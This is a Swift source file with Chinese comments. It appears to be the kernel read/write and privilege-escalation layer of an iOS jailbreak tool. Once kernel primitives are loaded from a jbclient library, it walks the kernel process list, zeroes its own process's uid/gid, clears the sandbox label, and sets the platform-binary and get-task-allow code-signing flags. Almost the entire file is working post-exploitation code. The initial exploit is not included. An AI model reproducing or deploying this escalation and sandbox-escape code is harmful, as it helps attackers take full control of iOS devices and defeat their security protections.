import Foundation
import Darwin

/// 内核读写与提权落地层：**拿到 kread/kwrite 之后的所有工程**
/// 初始漏洞（initial primitive）不在这里 —— 那是另一件事（见 README）
final class KernelRW {
    static let shared = KernelRW()

    // jbclient 提供的原语（dlsym 出来）
    private typealias FnRead = @convention(c) (UInt64, UnsafeMutableRawPointer, Int) -> Int32
    private typealias FnWrite = @convention(c) (UInt64, UnsafeRawPointer, Int) -> Int32
    private typealias FnKcall = @convention(c) (UInt64, UnsafeMutablePointer<UInt64>, Int) -> Int32

    private var kreadFn: FnRead?
    private var kwriteFn: FnWrite?
    private var kcallFn: FnKcall?

    private(set) var kernelBase: UInt64 = 0
    private(set) var slide: UInt64 = 0
    private(set) var ready = false

    /// 各版本需要调整的结构体偏移（默认值是 iOS 15/16 常见值，运行时用 patchfinder 校准）
    struct ProcOffsets {
        var pid: UInt64 = 0x60
        var listNext: UInt64 = 0x0
        var ucred: UInt64 = 0x100
        var csflags: UInt64 = 0x2A0
        var task: UInt64 = 0x18
    }
    var procOff = ProcOffsets()

    struct UcredOffsets {
        var uid: UInt64 = 0x18
        var gid: UInt64 = 0x1C
        var label: UInt64 = 0x78   // cr_label -> sandbox slot
        var amfi: UInt64 = 0x80
    }
    var ucredOff = UcredOffsets()

    // MARK: - 初始化

    /// 兼容对端的符号命名（从 OPEN 二进制实测）：
    ///   _ds_kwrite64 / _proc_find_by_name / _off_label_l_perpolicy_sandbox / _off_label_l_perpolicy_amfi
    /// 有就用他们的实现，没有就退到我们自己的 physrw 路径
    private typealias FnKw64 = @convention(c) (UInt64, UInt64) -> Int32
    private typealias FnProcByName = @convention(c) (UnsafePointer<CChar>?) -> UInt64
    private var dsKwrite64: FnKw64?
    private var procByName: FnProcByName?
    private(set) var perPolicySandboxOff: UInt64 = 0
    private(set) var perPolicyAmfiOff: UInt64 = 0

    func resolveTheirSymbols(_ h: UnsafeMutableRawPointer) -> [String: Any] {
        var log: [String] = []
        dsKwrite64 = sym(h, "ds_kwrite64")
        procByName = sym(h, "proc_find_by_name")
        if let p: UnsafeMutablePointer<UInt64> = sym(h, "off_label_l_perpolicy_sandbox") {
            perPolicySandboxOff = p.pointee
            log.append("perpolicy_sandbox=\(hex(perPolicySandboxOff))")
        }
        if let p: UnsafeMutablePointer<UInt64> = sym(h, "off_label_l_perpolicy_amfi") {
            perPolicyAmfiOff = p.pointee
            log.append("perpolicy_amfi=\(hex(perPolicyAmfiOff))")
        }
        log.append("ds_kwrite64=\(dsKwrite64 != nil) proc_find_by_name=\(procByName != nil)")
        return ["log": log, "kwrite64": dsKwrite64 != nil, "procbyname": procByName != nil]
    }

    /// 优先用对端同款 proc_find_by_name，退化到 allproc 遍历
    func findProc(named name: String) -> UInt64? {
        if let fn = procByName {
            let p = name.withCString { fn($0) }
            if p != 0 { return p }
        }
        return nil
    }

    /// 优先用对端同款 ds_kwrite64
    @discardableResult
    func kwrite64Compat(_ addr: UInt64, _ val: UInt64) -> Bool {
        if let fn = dsKwrite64 {
            if fn(addr, val) == 0 { return true }
        }
        return kwrite64(addr, val)
    }

    func prepare(jbHandle: UnsafeMutableRawPointer?) -> [String: Any] {
        var log: [String] = []
        guard let h = jbHandle else { return ["ok": false, "log": ["no jbclient"]] }

        kreadFn = sym(h, "physreadbuf_virt")
        kwriteFn = sym(h, "physwritebuf_virt")
        kcallFn = sym(h, "arm64_kcall")

        // 对端同款符号优先
        let theirs = resolveTheirSymbols(h)
        log.append("theirs: \(theirs["log"] ?? [])")

        if kreadFn == nil {
            kreadFn = sym(h, "kreadbuf_phys")
            kwriteFn = kwriteFn ?? sym(h, "kwritebuf_phys")
            log.append("fallback to phys variants")
        }
        log.append("kread=\(kreadFn != nil) kwrite=\(kwriteFn != nil) kcall=\(kcallFn != nil)")

        // kernel base：优先 jbclient 的导出，否则用已知符号反推
        if let fn: @convention(c) () -> UInt64 = sym(h, "jbclient_get_kernel_base") {
            kernelBase = fn()
            log.append("kbase(jbclient)=\(hex(kernelBase))")
        }
        if kernelBase == 0, let base = resolveKernelBaseBySymbol(h) {
            kernelBase = base
            log.append("kbase(sym)=\(hex(kernelBase))")
        }
        // 常见 arm64e 内核基址页对齐基线（供计算 slide 用）
        let canonicalBase: UInt64 = 0xFFFFFFF007004000
        if kernelBase != 0 {
            slide = kernelBase &- canonicalBase
            log.append("slide=\(hex(slide))")
        }

        ready = (kreadFn != nil && kwriteFn != nil && kernelBase != 0)
        return ["ok": ready, "kbase": hex(kernelBase), "slide": hex(slide), "log": log]
    }

    private func resolveKernelBaseBySymbol(_ h: UnsafeMutableRawPointer) -> UInt64? {
        // jbclient 里若暴露 get_vm_real_kernel_page_size，可据此校验；基址通常由 am64_kcall 返回
        guard let call = kcallFn else { return nil }
        var out = [UInt64](repeating: 0, count: 8)
        // 调 mach_absolute_time 只是为了验证 kcall 通路，不代表基址
        _ = call(0, &out, out.count)
        return nil
    }

    // MARK: - 读写

    func kread(_ addr: UInt64, _ size: Int) -> Data? {
        guard let fn = kreadFn, size > 0, size <= 0x4000 else { return nil }
        var buf = [UInt8](repeating: 0, count: size)
        let r = buf.withUnsafeMutableBytes { p in
            fn(addr, p.baseAddress!, size)
        }
        return r == 0 ? Data(buf) : nil
    }

    func kread64(_ addr: UInt64) -> UInt64? {
        guard let d = kread(addr, 8) else { return nil }
        return d.withUnsafeBytes { $0.load(as: UInt64.self) }
    }

    func kread32(_ addr: UInt64) -> UInt32? {
        guard let d = kread(addr, 4) else { return nil }
        return d.withUnsafeBytes { $0.load(as: UInt32.self) }
    }

    @discardableResult
    func kwrite(_ addr: UInt64, _ data: Data) -> Bool {
        guard let fn = kwriteFn, !data.isEmpty, data.count <= 0x4000 else { return false }
        let r = data.withUnsafeBytes { p in
            fn(addr, p.baseAddress!, data.count)
        }
        return r == 0
    }

    @discardableResult
    func kwrite64(_ addr: UInt64, _ val: UInt64) -> Bool {
        var v = val
        return kwrite(addr, Data(bytes: &v, count: 8))
    }

    @discardableResult
    func kwrite32(_ addr: UInt64, _ val: UInt32) -> Bool {
        var v = val
        return kwrite(addr, Data(bytes: &v, count: 4))
    }

    // MARK: - 符号定位

    /// 用我们自己的 kcache.py 生成的 KernelOffsets 表定位符号（fileoff → 运行时地址）
    func symbol(_ fileoff: UInt64) -> UInt64 {
        return canonicalBase &+ slide &+ fileoff
    }

    // MARK: - 进程遍历 / 提权

    private let canonicalBase: UInt64 = 0xFFFFFFF007004000

    func allprocHead(allprocFileoff: UInt64) -> UInt64? {
        return kread64(symbol(allprocFileoff))
    }

    func ourProc(allprocFileoff: UInt64) -> UInt64? {
        guard var p = allprocHead(allprocFileoff: allprocFileoff) else { return nil }
        let mypid = getpid()
        for _ in 0..<4096 {
            guard let pid = kread32(p &+ procOff.pid) else { return nil }
            if Int32(bitPattern: pid) == mypid { return p }
            guard let next = kread64(p &+ procOff.listNext) else { return nil }
            if next == 0 || next == p { return nil }
            p = next
        }
        return nil
    }

    /// 经典提权：把本进程 ucred 的 uid/gid 归零，并把 sandbox label 打空
    func gainRoot(allprocFileoff: UInt64) -> [String: Any] {
        var log: [String] = []
        guard ready else { return ["ok": false, "log": ["kernel rw not ready"]] }
        guard let proc = ourProc(allprocFileoff: allprocFileoff) else {
            return ["ok": false, "log": ["proc not found"]] }
        log.append("proc=\(hex(proc))")
        guard let ucred = kread64(proc &+ procOff.ucred) else {
            return ["ok": false, "log": log + ["ucred read fail"]] }
        log.append("ucred=\(hex(ucred))")

        _ = kwrite32(ucred &+ ucredOff.uid, 0)
        _ = kwrite32(ucred &+ ucredOff.gid, 0)
        log.append("uid/gid -> 0")

        // sandbox 逃逸：cr_label 里第 3 个 8 字节是 sandbox slot
        if let label = kread64(ucred &+ ucredOff.label) {
            _ = kwrite64(label &+ 0x10, 0)
            log.append("sandbox label cleared @\(hex(label))")
        }
        // csflags：置 platform binary + get-task-allow
        let CS_PLATFORM_BINARY: UInt32 = 0x04000000
        let CS_GET_TASK_ALLOW: UInt32 = 0x00000004
        if let cs = kread32(proc &+ procOff.csflags) {
            _ = kwrite32(proc &+ procOff.csflags, cs | CS_PLATFORM_BINARY | CS_GET_TASK_ALLOW)
            log.append("csflags \(hex(UInt64(cs))) -> platform+gettasks")
        }

        let ok = (geteuid() == 0)
        log.append("geteuid=\(geteuid())")
        return ["ok": ok, "proc": hex(proc), "ucred": hex(ucred), "log": log]
    }

    // MARK: - util

    private func hex(_ v: UInt64) -> String {
        return String(format: "0x%llX", v)
    }

    private func sym<T>(_ h: UnsafeMutableRawPointer, _ name: String) -> T? {
        guard let s = dlsym(h, name) else { return nil }
        return unsafeBitCast(s, to: T.self)
    }
}
